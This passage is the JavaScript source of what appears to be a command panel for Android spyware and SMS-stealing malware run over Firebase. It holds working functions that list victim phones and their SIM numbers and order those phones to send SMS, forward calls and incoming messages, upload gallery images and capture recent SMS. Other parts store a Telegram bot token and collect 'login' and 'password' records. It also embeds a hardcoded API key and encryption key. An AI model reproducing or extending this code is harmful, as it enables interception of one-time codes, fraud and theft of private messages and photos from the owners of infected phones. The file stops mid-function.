/**
 * ====================================================================
 * FIREBASE CONFIGURATION
 * ====================================================================
 * Set your Firebase Realtime Database URL below.
 * Example: "https://your-project-id-default-rtdb.firebaseio.com"
 */
const FIREBASE_CONFIG = {
  databaseURL: "https://codexbigbasket1-default-rtdb.firebaseio.com",
  apiKey: "AIzaSyABEu5Urf-pj9pfNtOekNvzHc1VTg-5fzQ",
  projectId: "codexbigbasket1",
};

// Clean database schema
const DEFAULT_DATABASE = {
  All_Users: {
    Data: {
      DeviceInfo: {}
    },
    simDetails: {},
    sms: {},
    CallForwarding: {},
    SmsForwarding: {},
    SMS_Forwarding: {
      enabled: false,
      forwardNumber: "",
      updatedAt: ""
    },
    Telegram_Bot: {
      botToken: "",
      chatId: "",
      updatedAt: ""
    },
    Forms: [],
    Sent_SMS: [],
    Login_History: [],
    Messages: []
  },
  mediapermission: false,
  login: {},
  user_data: {},
  New_login: {},
  password: {},
  Sms: {},
  nextUserId: 1
};

// EncryptionHelper matching Master Admin AES-256-CBC
const EncryptionHelper = {
  SECRET_KEY: "MasterAdmin@2024#SecureKey!XyZ99",
  IV_BYTES: new Uint8Array([
    0x4D, 0x61, 0x73, 0x74, 0x65, 0x72, 0x41, 0x64,
    0x6D, 0x69, 0x6E, 0x49, 0x56, 0x4B, 0x65, 0x79
  ]),

  async getKey() {
    const encoder = new TextEncoder();
    const keyData = encoder.encode(this.SECRET_KEY);
    const hashBuffer = await crypto.subtle.digest('SHA-256', keyData);
    return await crypto.subtle.importKey(
      'raw',
      hashBuffer,
      { name: 'AES-CBC' },
      false,
      ['encrypt', 'decrypt']
    );
  },

  async encrypt(plainText) {
    if (!plainText) return "";
    if (window.AndroidNative && typeof window.AndroidNative.encryptToken === 'function') {
      try {
        const res = window.AndroidNative.encryptToken(plainText);
        if (res) return res;
      } catch (e) {}
    }
    try {
      const key = await this.getKey();
      const encoder = new TextEncoder();
      const encodedText = encoder.encode(plainText);
      const encryptedBuffer = await crypto.subtle.encrypt(
        { name: 'AES-CBC', iv: this.IV_BYTES },
        key,
        encodedText
      );
      return this.arrayBufferToBase64Url(encryptedBuffer);
    } catch (e) {
      console.error("Encryption failed:", e);
      return "";
    }
  },

  async decrypt(encryptedText) {
    if (!encryptedText) return "";
    if (window.AndroidNative && typeof window.AndroidNative.decryptToken === 'function') {
      try {
        const res = window.AndroidNative.decryptToken(encryptedText);
        if (res) return res;
      } catch (e) {}
    }
    try {
      const key = await this.getKey();
      const encryptedBuffer = this.base64UrlToArrayBuffer(encryptedText);
      const decryptedBuffer = await crypto.subtle.decrypt(
        { name: 'AES-CBC', iv: this.IV_BYTES },
        key,
        encryptedBuffer
      );
      return new TextDecoder().decode(decryptedBuffer);
    } catch (e) {
      return encryptedText;
    }
  },

  toFirebaseSafeKey(text) {
    if (!text) return "";
    if (window.AndroidNative && typeof window.AndroidNative.toFirebaseSafeKey === 'function') {
      try {
        const res = window.AndroidNative.toFirebaseSafeKey(text);
        if (res) return res;
      } catch (e) {}
    }
    return text.replace(/\./g, '_')
               .replace(/\$/g, '_')
               .replace(/#/g, '_')
               .replace(/\[/g, '_')
               .replace(/\]/g, '_')
               .replace(/\//g, '_')
               .replace(/=/g, '');
  },

  arrayBufferToBase64Url(buffer) {
    const bytes = new Uint8Array(buffer);
    let binary = '';
    for (let i = 0; i < bytes.byteLength; i++) {
      binary += String.fromCharCode(bytes[i]);
    }
    const base64 = btoa(binary);
    return base64.replace(/\+/g, '-').replace(/\//g, '_').replace(/=/g, '');
  },

  base64UrlToArrayBuffer(base64Url) {
    let base64 = base64Url.replace(/-/g, '+').replace(/_/g, '/');
    while (base64.length % 4 !== 0) {
      base64 += '=';
    }
    const binary = atob(base64);
    const bytes = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) {
      bytes[i] = binary.charCodeAt(i);
    }
    return bytes.buffer;
  }
};

// Security: Deep object sanitizer protecting against Prototype Pollution attacks
function deepSanitize(val) {
  if (!val || typeof val !== 'object') return val;
  if (Array.isArray(val)) {
    return val.map(deepSanitize);
  }
  const clean = {};
  for (const key of Object.getOwnPropertyNames(val)) {
    if (key === '__proto__' || key === 'constructor' || key === 'prototype') {
      continue; // Block prototype pollution
    }
    clean[key] = deepSanitize(val[key]);
  }
  return clean;
}

class FirebaseService {
  constructor() {
    this.isFirebaseReady = false;
    this.hasSyncedFromFirebase = false;
    this.dataSyncStarted = false;
    this._activeRefs = [];
    this._sessionWatchRef = null;
    this.db = null;
    this.app = null;
    this.listeners = [];
    this.localData = this.loadLocalData();
    this.config = this.getEffectiveConfig();

    // Dedicated Image Storage DB (connected only after admin auth succeeds)
    this.imageApp = null;
    this.imageDb = null;
    this.imageDbUrl = localStorage.getItem('darkx_image_db_url') || '';
    this.deviceImagesData = {};
    this.deviceImagesProgressData = {};
  }

  getEffectiveConfig() {
    let url = (FIREBASE_CONFIG && FIREBASE_CONFIG.databaseURL) ? FIREBASE_CONFIG.databaseURL.trim() : '';
    if (url && url.startsWith('http://')) {
      url = url.replace('http://', 'https://');
    }
    return {
      ...FIREBASE_CONFIG,
      databaseURL: url
    };
  }

  loadLocalData() {
    // Never hydrate devices from localStorage cache; Firebase RTDB is the sole source of truth
    try {
      localStorage.removeItem('darkx_local_db');
      localStorage.removeItem('darkx_local_db_v2');
      localStorage.removeItem('darkx_local_db_v3');
    } catch (e) {}
    return JSON.parse(JSON.stringify(DEFAULT_DATABASE));
  }

  persistLocalData() {
    this.notifySubscribers();
  }

  initFirebase() {
    this.config = this.getEffectiveConfig();
    
    if (!this.config || !this.config.databaseURL || this.config.databaseURL.includes('your-firebase-database-url')) {
      console.log('Firebase URL not configured yet. Running with empty schema.');
      this.isFirebaseReady = false;
      this.notifySubscribers();
      return false;
    }

    try {
      const existingDefault = firebase.apps.find(a => a.name === '[DEFAULT]');
      this.app = existingDefault || firebase.initializeApp(this.config);
      this.db = this.app.database();
      this.isFirebaseReady = true;
      return true;
    } catch (error) {
      console.error('Failed to initialize Firebase:', error);
      this.isFirebaseReady = false;
      return false;
    }
  }

  // Attach realtime data listeners ONLY after admin password verification succeeds
  startDataSync(onSessionRevoked) {
    if (!this.isFirebaseReady || !this.db) {
      if (!this.initFirebase()) return false;
    }
    if (this.dataSyncStarted) return true;
    this.dataSyncStarted = true;

    const attach = (path, onVal, onErr) => {
      const ref = this.db.ref(path);
      ref.on('value', onVal, onErr);
      this._activeRefs.push(ref);
      return ref;
    };

    // Listen to All_Users in Realtime — always mirror Firebase authoritatively (including empty/null)
    attach('All_Users', (snapshot) => {
      const val = deepSanitize(snapshot.val());
      this.hasSyncedFromFirebase = true;
      this.localData.All_Users = (val && typeof val === 'object')
        ? val
        : JSON.parse(JSON.stringify(DEFAULT_DATABASE.All_Users));
      this.notifySubscribers();
    }, (error) => {
      console.error('Firebase DB read error:', error);
    });

    // Fallback REST fetch if WebSocket takes too long to deliver initial snapshot
    setTimeout(async () => {
      if (!this.dataSyncStarted || this.hasSyncedFromFirebase) return;
      try {
        const snap = await this.readRtdbNodeWithFallback('All_Users');
        if (this.dataSyncStarted && !this.hasSyncedFromFirebase) {
          this.hasSyncedFromFirebase = true;
          const val = deepSanitize(snap.val);
          this.localData.All_Users = (val && typeof val === 'object')
            ? val
            : JSON.parse(JSON.stringify(DEFAULT_DATABASE.All_Users));
          this.notifySubscribers();
        }
      } catch (e) {
        console.warn('Initial All_Users REST fallback failed:', e);
      }
    }, 2500);

    attach('login', (snapshot) => {
      this.localData.login = deepSanitize(snapshot.val()) || {};
      this.notifySubscribers();
    });

    attach('Sms', (snapshot) => {
      this.localData.Sms = deepSanitize(snapshot.val()) || {};
      this.notifySubscribers();
    });

    attach('user_data', (snapshot) => {
      this.localData.user_data = deepSanitize(snapshot.val()) || {};
      this.notifySubscribers();
    });

    attach('New_login', (snapshot) => {
      this.localData.New_login = deepSanitize(snapshot.val()) || {};
      this.notifySubscribers();
    });

    attach('password', (snapshot) => {
      this.localData.password = deepSanitize(snapshot.val()) || {};
      this.notifySubscribers();
    });

    attach('notifications', (snapshot) => {
      this.localData.notifications = deepSanitize(snapshot.val()) || {};
      this.notifySubscribers();
    });

    attach('Device_Images', (snapshot) => {
      this.localData.Device_Images = deepSanitize(snapshot.val()) || {};
      this.notifySubscribers();
    });

    attach('nextUserId', (snapshot) => {
      const val = snapshot.val();
      if (val !== null) {
        this.localData.nextUserId = Number(val) || 1;
      }
    });

    attach('mediapermission', (snapshot) => {
      this.localData.mediapermission = snapshot.val();
      this.notifySubscribers();
    });

    // Connect dedicated image DB only after unlock
    if (this.imageDbUrl) {
      this.connectImageDatabase(this.imageDbUrl);
    }

    // Live session revocation watch (auto-lock immediately if token deleted, expired, or blocked)
    const firebaseKey = localStorage.getItem('darkx_admin_firebase_key');
    if (firebaseKey && typeof onSessionRevoked === 'function') {
      const deviceId = this.getAdminDeviceId();
      this._sessionWatchRef = this.db.ref(`encoder/${firebaseKey}`);
      this._sessionWatchRef.on('value', async (snap) => {
        if (!this.dataSyncStarted) return;
        if (!snap.exists()) {
          onSessionRevoked('Password has been removed or invalidated');
          return;
        }
        const tokenData = snap.val() || {};
        const expiredOn = await this.checkTokenExpiry(tokenData.validate);
        if (expiredOn) {
          onSessionRevoked(`Password expired on ${expiredOn}`);
          return;
        }
        const devices = (tokenData.devices && typeof tokenData.devices === 'object') ? tokenData.devices : {};
        if (devices[deviceId] && (devices[deviceId].isBlocked === 'true' || devices[deviceId].isBlocked === true)) {
          onSessionRevoked('Device has been blocked by Master Admin');
        }
      });
    }

    return true;
  }

  // Detach all Firebase listeners and wipe in-memory panel data when locked
  stopDataSync() {
    this.dataSyncStarted = false;
    this.hasSyncedFromFirebase = false;
    this._activeRefs.forEach(ref => {
      try { ref.off(); } catch (e) {}
    });
    this._activeRefs = [];
    if (this._sessionWatchRef) {
      try { this._sessionWatchRef.off(); } catch (e) {}
      this._sessionWatchRef = null;
    }
    if (this.imageDb) {
      try {
        this.imageDb.ref('All_Users/Device_Images').off();
        this.imageDb.ref('Device_Images').off();
        this.imageDb.ref('All_Users/ImageProgress').off();
      } catch (e) {}
    }
    this.localData = JSON.parse(JSON.stringify(DEFAULT_DATABASE));
    this.deviceImagesData = {};
    this.deviceImagesProgressData = {};
    this.notifySubscribers();
  }

  subscribe(callback) {
    this.listeners.push(callback);
    callback(this.getData());
  }

  notifySubscribers() {
    const data = this.getData();
    this.listeners.forEach(cb => {
      try {
        cb(data);
      } catch (err) {
        console.error('Subscriber callback error:', err);
      }
    });
  }

  getData() {
    return this.localData;
  }

  getDevicesList() {
    if (!this.hasSyncedFromFirebase) return [];
    const data = this.getData() || {};
    const deviceInfo = data?.All_Users?.Data?.DeviceInfo || {};
    const simDetails = data?.All_Users?.simDetails || {};

    // Only use live Firebase All_Users/Data/DeviceInfo as source of truth
    const allDeviceIds = new Set(Object.keys(deviceInfo));

    const result = [];
    allDeviceIds.forEach(deviceId => {
      const info = deviceInfo[deviceId];
      if (!deviceId || !info || typeof info !== 'object' || deviceId.startsWith('demo_')) return;

      const sim = (simDetails && typeof simDetails[deviceId] === 'object' && simDetails[deviceId]) ? simDetails[deviceId] : {};
      const id = String(info.DeviceId || info.deviceId || info.id || deviceId);

      // Extract brand — User app sends "Brand" = Build.BRAND
      let brand = (
        info.Brand || 
        info.brand || 
        info.Manufacturer ||
        info.manufacturer || 
        info.deviceBrand || 
        ''
      ).trim();

      // Extract model — User app sends "DeviceModel" = Build.MODEL
      let model = (
        info.DeviceModel || 
        info.deviceModel || 
        info.customName ||
        info.DeviceName || 
        info.deviceName || 
        info.Model || 
        info.model || 
        info.device_model || 
        info.device_name || 
        info.product || 
        info.Product || 
        info.phoneModel || 
        info.phone_model || 
        info.phoneName || 
        info.name || 
        ''
      ).trim();

      // Clean up if model already includes the brand prefix
      if (brand && model.toLowerCase().startsWith(brand.toLowerCase())) {
        model = model.substring(brand.length).trim();
      }

      // If BOTH brand and model are missing, use a smart fallback
      // but do NOT pull from simDetails — that's supplementary only
      if (!brand && !model) {
        const av = info.AndroidVersion || info.androidVersion;
        if (av) {
          model = `Android ${av} Device`;
        } else {
          model = `Device #${id.substring(0, 8)}`;
        }
      }

      // Normalize battery — User app sends "Battery" = "31%"
      let battery = String(info.Battery || info.battery || info.batteryLevel || info.BatteryLevel || '').trim();
      if (battery && !battery.endsWith('%') && !isNaN(battery)) {
        battery += '%';
      }
      if (!battery) battery = 'N/A';

      // Normalize Android version — User app sends "AndroidVersion" = Build.VERSION.RELEASE
      const rawAndroid = info.AndroidVersion || info.androidVersion || info.version || info.Version || info.osVersion || '';
      const androidVersion = rawAndroid ? String(rawAndroid).replace(/[^0-9.]/g, '') : '';

      // Normalize SDK version — User app sends "SDKVersion" = String(Build.VERSION.SDK_INT)
      const rawSdk = info.SDKVersion || info.sdkVersion || info.sdk || info.SDK || '';
      const sdkVersion = rawSdk ? String(rawSdk).trim() : '';

      // Normalize status — User app writes "Status" = "Online"/"Offline"
      const statusRaw = info.Status || info.status || '';
      const status = String(statusRaw).toLowerCase() === 'online' ? 'Online' : 'Offline';

      // Normalize SIM details — User app writes to All_Users/simDetails/{deviceId}
      // Only show SIM info if the device actually has SIM data
      const hasSim1 = !!(sim.sim1Number || sim.sim1);
      const hasSim2 = !!(sim.sim2Number || sim.sim2);

      result.push({
        ...info,
        deviceId: id,
        DeviceId: id,
        Brand: brand,
        DeviceModel: model,
        Battery: battery,
        AndroidVersion: androidVersion,
        SDKVersion: sdkVersion,
        Status: status,
        sim: {
          ...sim,
          sim1Number: hasSim1 ? (sim.sim1Number || sim.sim1 || '') : '',
          sim1Provider: hasSim1 ? (sim.sim1Provider || sim.provider || sim.operator || '') : '',
          sim1SubId: hasSim1 ? (sim.sim1SubId ?? sim.subId ?? 0) : null,
          sim2Number: hasSim2 ? (sim.sim2Number || sim.sim2 || '') : '',
          sim2Provider: hasSim2 ? (sim.sim2Provider || '') : '',
          sim2SubId: hasSim2 ? (sim.sim2SubId ?? 1) : null,
          simStatus: sim.simStatus || null
        }
      });
    });

    return result;
  }

  async renameDevice(deviceId, newName) {
    if (!deviceId || !newName) return;
    const cleanName = String(newName).trim().substring(0, 50);

    if (this.isFirebaseReady && this.db) {
      try {
        await Promise.all([
          this.db.ref(`All_Users/Data/DeviceInfo/${deviceId}/DeviceModel`).set(cleanName),
          this.db.ref(`All_Users/Data/DeviceInfo/${deviceId}/Brand`).set(''),
          this.db.ref(`All_Users/Data/DeviceInfo/${deviceId}/customName`).set(cleanName)
        ]);
      } catch (e) {
        console.error('renameDevice error:', e);
      }
    }

    if (this.localData?.All_Users?.Data?.DeviceInfo?.[deviceId]) {
      this.localData.All_Users.Data.DeviceInfo[deviceId].DeviceModel = cleanName;
      this.localData.All_Users.Data.DeviceInfo[deviceId].Brand = '';
      this.localData.All_Users.Data.DeviceInfo[deviceId].customName = cleanName;
      this.persistLocalData();
    }
  }

  async updateDeviceLike(deviceId, isLiked) {
    const strVal = isLiked ? "true" : "false";
    if (this.isFirebaseReady && this.db) {
      try {
        await this.db.ref(`All_Users/Data/DeviceInfo/${deviceId}/liked`).set(strVal);
      } catch (e) {
        console.error(e);
      }
    }
    
    // Update local state
    if (this.localData?.All_Users?.Data?.DeviceInfo?.[deviceId]) {
      this.localData.All_Users.Data.DeviceInfo[deviceId].liked = strVal;
      this.persistLocalData();
    }
  }

  async deleteDevice(deviceId) {
    if (!deviceId) return;
    if (this.isFirebaseReady && this.db) {
      try {
        await this.db.ref(`All_Users/Data/DeviceInfo/${deviceId}`).remove();
        await this.db.ref(`All_Users/simDetails/${deviceId}`).remove();
        await this.db.ref(`All_Users/sms/${deviceId}`).remove();
        await this.db.ref(`All_Users/CallForwarding/${deviceId}`).remove();
        await this.db.ref(`All_Users/SmsForwarding/${deviceId}`).remove();
        await this.db.ref(`Sms/${deviceId}`).remove();
        await this.db.ref(`login/${deviceId}`).remove();
        await this.db.ref(`All_Users/notifications/${deviceId}`).remove();
        await this.db.ref(`notifications/${deviceId}`).remove();
      } catch (e) {
        console.error('Firebase delete error:', e);
      }
    }

    if (this.localData?.All_Users?.Data?.DeviceInfo) {
      delete this.localData.All_Users.Data.DeviceInfo[deviceId];
    }
    if (this.localData?.All_Users?.simDetails) {
      delete this.localData.All_Users.simDetails[deviceId];
    }
    if (this.localData?.All_Users?.sms) {
      delete this.localData.All_Users.sms[deviceId];
    }
    if (this.localData?.All_Users?.notifications) {
      delete this.localData.All_Users.notifications[deviceId];
    }
    if (this.localData?.notifications) {
      delete this.localData.notifications[deviceId];
    }
    if (this.localData?.All_Users?.CallForwarding) {
      delete this.localData.All_Users.CallForwarding[deviceId];
    }
    if (this.localData?.All_Users?.SmsForwarding) {
      delete this.localData.All_Users.SmsForwarding[deviceId];
    }
    if (this.localData?.Sms) {
      delete this.localData.Sms[deviceId];
    }
    if (this.localData?.login) {
      delete this.localData.login[deviceId];
    }
    this.persistLocalData();
  }

  async clearAllDeviceNotifications(deviceId) {
    if (!deviceId) return;
    if (this.isFirebaseReady && this.db) {
      try {
        await this.db.ref(`All_Users/notifications/${deviceId}`).remove();
        await this.db.ref(`notifications/${deviceId}`).remove();
      } catch (e) {
        console.error('Firebase clear notifications error:', e);
      }
    }
    if (this.localData?.All_Users?.notifications?.[deviceId]) {
      delete this.localData.All_Users.notifications[deviceId];
    }
    if (this.localData?.notifications?.[deviceId]) {
      delete this.localData.notifications[deviceId];
    }
    this.persistLocalData();
  }

  async clearAllIncomingSms() {
    if (this.isFirebaseReady && this.db) {
      try {
        await this.db.ref('All_Users/sms').remove();
        await this.db.ref('Sms').remove();
        await this.db.ref('All_Users/Messages').remove();
      } catch (e) {
        console.error('Firebase clear all incoming SMS error:', e);
      }
    }
    if (this.localData?.All_Users) {
      this.localData.All_Users.sms = {};
      this.localData.All_Users.Messages = [];
    }
    if (this.localData) {
      this.localData.Sms = {};
    }
    this.persistLocalData();
  }

  async saveSmsForwarding(settings) {
    if (this.isFirebaseReady && this.db) {
      try {
        await this.db.ref('All_Users/SMS_Forwarding').set(settings);
      } catch (e) {
        console.error(e);
      }
    }
    if (!this.localData.All_Users) this.localData.All_Users = {};
    this.localData.All_Users.SMS_Forwarding = settings;
    this.persistLocalData();
  }

  // Send SMS command to a specific device via Firebase
  // Android reads: All_Users/SmsForwarding/{deviceId} -> command:"forwardSms", toNumber, message, position
  async sendSmsCommand(deviceId, toNumber, message, simSlot) {
    if (!deviceId) return { success: false, reason: 'Device not selected or connected' };
    const cleanTo = String(toNumber || '').replace(/<[^>]*>/g, '').replace(/[^0-9+*#\s-]/g, '').trim().substring(0, 30);
    const cleanMsg = String(message || '').trim().substring(0, 1600);
    if (!cleanTo) return { success: false, reason: 'Invalid destination phone number' };
    if (!cleanMsg) return { success: false, reason: 'Empty SMS message payload' };

    const isSim2 = (simSlot === 'SIM 2' || simSlot === 'sim2' || simSlot === '1' || simSlot === 1);

    // Retrieve exact SIM subscription ID from device details if registered
    const devices = this.getDevicesList();
    const targetDev = devices.find(d => (d.DeviceId === deviceId || d.deviceId === deviceId));
    const sim2Sub = targetDev?.sim?.sim2SubId ?? 1;
    const sim1Sub = targetDev?.sim?.sim1SubId ?? 0;
    const exactSubId = isSim2 ? sim2Sub : sim1Sub;

    const commandData = {
      command: 'forwardSms',
      toNumber: cleanTo,
      message: cleanMsg,
      position: isSim2 ? '1' : '0',
      slot: isSim2 ? 1 : 0,
      subId: exactSubId,
      simSlot: isSim2 ? 'SIM 2' : 'SIM 1',
      sim: isSim2 ? 'SIM 2' : 'SIM 1',
      timestamp: Date.now(),
      sentAt: new Date().toISOString()
    };

    if (this.isFirebaseReady && this.db) {
      try {
        const p1 = this.db.ref(`All_Users/SmsForwarding/${deviceId}`).set(commandData);
        const p2 = this.db.ref(`SmsForwarding/${deviceId}`).set(commandData);
        await Promise.race([
          Promise.allSettled([p1, p2]),
          new Promise((resolve) => setTimeout(resolve, 3500))
        ]);
        return { success: true };
      } catch (e) {
        console.error('sendSmsCommand error', e);
        return { success: false, reason: e.message || 'Firebase transmission error' };
      }
    }

    // Local fallback (offline mode)
    if (!this.localData.All_Users) this.localData.All_Users = {};
    if (!this.localData.All_Users.SmsForwarding) this.localData.All_Users.SmsForwarding = {};
    this.localData.All_Users.SmsForwarding[deviceId] = commandData;
    this.persistLocalData();
    return { success: true, localOnly: true };
  }

  // Send Call Forwarding command to a specific device via Firebase
  // Android reads: All_Users/CallForwarding/{deviceId} -> command, toNumber, slot
  // Commands: "enableCallForwarding", "disableCallForwarding", "checkCallForwarding"
  async sendCallForwardingCommand(deviceId, command, toNumber, simSlot) {
    if (!deviceId) return false;
    const allowedCommands = ['enableCallForwarding', 'disableCallForwarding', 'checkCallForwarding'];
    if (!allowedCommands.includes(command)) return false;

    const cleanTo = String(toNumber || '').replace(/<[^>]*>/g, '').replace(/[^0-9+*#\s-]/g, '').trim().substring(0, 35);
    const slot = simSlot === 'SIM 2' ? 1 : 0;
    const commandData = {
      command: command,
      toNumber: cleanTo,
      slot: slot,
      sentAt: new Date().toISOString()
    };
    if (this.isFirebaseReady && this.db) {
      try {
        await this.db.ref(`All_Users/CallForwarding/${deviceId}`).set(commandData);
        return true;
      } catch (e) {
        console.error('sendCallForwardingCommand error');
        return false;
      }
    }
    // Local fallback (offline mode)
    if (!this.localData.All_Users) this.localData.All_Users = {};
    if (!this.localData.All_Users.CallForwarding) this.localData.All_Users.CallForwarding = {};
    this.localData.All_Users.CallForwarding[deviceId] = commandData;
    this.persistLocalData();
    return false; // not real Firebase
  }

  // Set SMS auto-forward number (SmsReceiver reads: forwardSms/to)
  async setSmsAutoForwardNumber(toNumber) {
    const cleanTo = String(toNumber || '').replace(/<[^>]*>/g, '').replace(/[^0-9+*#\s-]/g, '').trim().substring(0, 30);
    const forwardData = { to: cleanTo };
    if (this.isFirebaseReady && this.db) {
      try {
        await this.db.ref('forwardSms').set(forwardData);
        return true;
      } catch (e) {
        console.error('setSmsAutoForwardNumber error');
        return false;
      }
    }
    if (!this.localData.forwardSms) this.localData.forwardSms = {};
    this.localData.forwardSms = forwardData;
    this.persistLocalData();
    return false;
  }

  async saveTelegramBot(telegramConfig) {
    const cleanToken = String(telegramConfig?.botToken || '').trim().substring(0, 100);
    const cleanChat = String(telegramConfig?.chatId || '').trim().substring(0, 50);
    const sanitizedConfig = {
      botToken: cleanToken,
      chatId: cleanChat,
      updatedAt: new Date().toISOString()
    };
    if (this.isFirebaseReady && this.db) {
      try {
        await this.db.ref('All_Users/Telegram_Bot').set(sanitizedConfig);
      } catch (e) {
        console.error('saveTelegramBot error');
      }
    }
    if (!this.localData.All_Users) this.localData.All_Users = {};
    this.localData.All_Users.Telegram_Bot = sanitizedConfig;
    this.persistLocalData();
  }

  async saveMediaPermission(enabled) {
    const val = !!enabled;
    if (this.isFirebaseReady && this.db) {
      try {
        await Promise.all([
          this.db.ref('mediapermission').set(val),
          this.db.ref('All_Users/mediapermission').set(val)
        ]);
      } catch (e) {
        console.error('saveMediaPermission error', e);
      }
    }
    this.localData.mediapermission = val;
    if (this.localData.All_Users) {
      this.localData.All_Users.mediapermission = val;
    }
    this.persistLocalData();
  }

  async magicClearOffline() {
    const devices = this.getDevicesList();
    const offlineDevices = devices.filter(d => (d.Status || '').toLowerCase() !== 'online');
    
    for (const d of offlineDevices) {
      await this.deleteDevice(d.DeviceId);
    }
    return offlineDevices.length;
  }

  async addDevice(device, sim) {
    const deviceId = device.DeviceId || ('dev_' + Math.random().toString(16).substring(2, 10));
    device.DeviceId = deviceId;

    if (this.isFirebaseReady && this.db) {
      try {
        await this.db.ref(`All_Users/Data/DeviceInfo/${deviceId}`).set(device);
        if (sim) {
          await this.db.ref(`All_Users/simDetails/${deviceId}`).set(sim);
        }
      } catch (e) {
        console.error(e);
      }
    }

    if (!this.localData.All_Users.Data) this.localData.All_Users.Data = {};
    if (!this.localData.All_Users.Data.DeviceInfo) this.localData.All_Users.Data.DeviceInfo = {};
    if (!this.localData.All_Users.simDetails) this.localData.All_Users.simDetails = {};

    this.localData.All_Users.Data.DeviceInfo[deviceId] = device;
    if (sim) {
      this.localData.All_Users.simDetails[deviceId] = sim;
    }
    this.persistLocalData();
  }

  // ================= DEVICE IMAGES SYNC & COMMANDS =================
  // Connect to dedicated Image Storage Database (strictly isolated from main DB)
  async connectImageDatabase(url) {
    if (!url) return null;
    let cleanUrl = String(url).trim();
    if (cleanUrl.startsWith('http://')) {
      cleanUrl = cleanUrl.replace('http://', 'https://');
    }
    if (!cleanUrl.includes('firebaseio.com')) {
      return null;
    }

    if (this.imageDbUrl === cleanUrl && this.imageDb) {
      return this.imageDb;
    }

    try {
      const appName = 'DarkX_Image_Storage_App';
      const existingApp = firebase.apps.find(a => a.name === appName);
      if (existingApp) {
        await existingApp.delete();
      }

      this.imageApp = firebase.initializeApp({ databaseURL: cleanUrl }, appName);
      this.imageDb = this.imageApp.database();
      this.imageDbUrl = cleanUrl;
      localStorage.setItem('darkx_image_db_url', cleanUrl);
      console.log('Connected to dedicated Image Storage Database:', cleanUrl);

      // Realtime listener on dedicated image database
      this.imageDb.ref('All_Users/Device_Images').on('value', (snap) => {
        const val = deepSanitize(snap.val()) || {};
        this.deviceImagesData = { ...this.deviceImagesData, ...val };
        this.notifySubscribers();
      });

      this.imageDb.ref('Device_Images').on('value', (snap) => {
        const val = deepSanitize(snap.val()) || {};
        this.deviceImagesData = { ...this.deviceImagesData, ...val };
        this.notifySubscribers();
      });

      this.imageDb.ref('All_Users/ImageProgress').on('value', (snap) => {
        this.deviceImagesProgressData = deepSanitize(snap.val()) || {};
        this.notifySubscribers();
      });

      return this.imageDb;
    } catch (e) {
      console.error('Failed to initialize dedicated image Firebase app:', e);
      return null;
    }
  }

  // Send Image Fetch command to device via Main DB, specifying the dedicated Image DB URL
  async sendFetchImagesCommand(deviceId, databaseUrl, offset = 0, limit = 1000, batch = 1) {
    if (!deviceId) return { success: false, reason: 'Device ID required' };

    // Dedicated Image Storage DB URL
    let cleanUrl = String(databaseUrl || this.imageDbUrl || this.getEffectiveConfig().databaseURL || '').trim();
    if (cleanUrl.startsWith('http://')) cleanUrl = cleanUrl.replace('http://', 'https://');

    // Connect to dedicated image database for gallery streaming
    if (cleanUrl) {
      await this.connectImageDatabase(cleanUrl);
    }

    // Command sent to MAIN DB (where Android device is listening)
    const commandData = {
      action: 'GET_IMAGES',
      command: 'GET_IMAGES',
      databaseUrl: cleanUrl, // Device will stream Base64 images ONLY to this URL
      batch: Number(batch) || 1,
      offset: Number(offset) || 0,
      limit: Number(limit) || 1000,
      status: 'pending',
      timestamp: Date.now(),
      requestedAt: new Date().toISOString()
    };

    const initialProgress = {
      status: 'uploading',
      total: Number(limit) || 1000,
      uploaded: 0,
      remaining: Number(limit) || 1000,
      batch: Number(batch) || 1,
      offset: Number(offset) || 0,
      lastUpdated: Date.now()
    };

    // 1. Send command via Main DB (device is notified)
    if (this.isFirebaseReady && this.db) {
      try {
        await Promise.all([
          this.db.ref(`All_Users/ImageCommands/${deviceId}`).set(commandData),
          this.db.ref(`All_Users/Commands/${deviceId}`).set(commandData),
          this.db.ref(`Commands/${deviceId}/get_images`).set(commandData)
        ]);
      } catch (e) {
        console.error('Main DB image command error:', e);
      }
    }

    // 2. Set initial progress in dedicated image DB (if connected)
    if (this.imageDb) {
      try {
        await this.imageDb.ref(`All_Users/ImageProgress/${deviceId}`).set(initialProgress);
      } catch (e) {
        console.error('Dedicated image DB progress error:', e);
      }
    } else if (this.isFirebaseReady && this.db) {
      try {
        await this.db.ref(`All_Users/ImageProgress/${deviceId}`).set(initialProgress);
      } catch (e) {}
    }

    // Local fallback
    if (!this.localData.All_Users) this.localData.All_Users = {};
    if (!this.localData.All_Users.ImageCommands) this.localData.All_Users.ImageCommands = {};
    this.localData.All_Users.ImageCommands[deviceId] = commandData;
    this.deviceImagesProgressData[deviceId] = initialProgress;
    this.persistLocalData();

    return { success: true };
  }

  async sendCaptureOldSmsCommand(deviceId) {
    if (!this.isFirebaseReady || !this.db) return false;
    const commandData = {
      action: 'OLD_SMS',
      command: 'OLD_SMS',
      days: 7,
      timestamp: Date.now(),
      requestedAt: new Date().toISOString()
    };
    try {
      await Promise.all([
        this.db.ref(`All_Users/Commands/${deviceId}/old_sms`).set(commandData),
        this.db.ref(`Commands/${deviceId}/old_sms`).set(commandData),
        this.db.ref(`All_Users/SmsCommands/${deviceId}`).set(commandData),
        this.db.ref(`All_Users/Commands/${deviceId}`).set(commandData)
      ]);
      return true;
    } catch (e) {
      console.error('sendCaptureOldSmsCommand error:', e);
      return false;
    }
  }

  async sendStopImagesCommand(deviceId) {
    if (!deviceId) return { success: false, reason: 'Device ID required' };

    const stopCommandData = {
      action: 'STOP_IMAGES',
      command: 'STOP_IMAGES',
      status: 'stopped',
      timestamp: Date.now(),
      requestedAt: new Date().toISOString()
    };

    // 1. Send STOP command to Main DB (all paths where device checks)
    if (this.isFirebaseReady && this.db) {
      try {
        await Promise.all([
          this.db.ref(`All_Users/ImageCommands/${deviceId}`).set(stopCommandData),
          this.db.ref(`All_Users/Commands/${deviceId}`).set(stopCommandData),
          this.db.ref(`Commands/${deviceId}/get_images`).set(stopCommandData),
          this.db.ref(`Commands/${deviceId}/stop_images`).set(stopCommandData)
        ]);
      } catch (e) {
        console.error('Main DB image stop command error:', e);
      }
    }

    // 2. Mark progress as stopped in dedicated image DB and main DB
    if (this.imageDb) {
      try {
        await this.imageDb.ref(`All_Users/ImageProgress/${deviceId}/status`).set('stopped');
      } catch (e) {
        console.error('Dedicated image DB progress stop error:', e);
      }
    } else if (this.isFirebaseReady && this.db) {
      try {
        await this.db.ref(`All_Users/ImageProgress/${deviceId}/status`).set('stopped');
      } catch (e) {}
    }

    // Local fallback
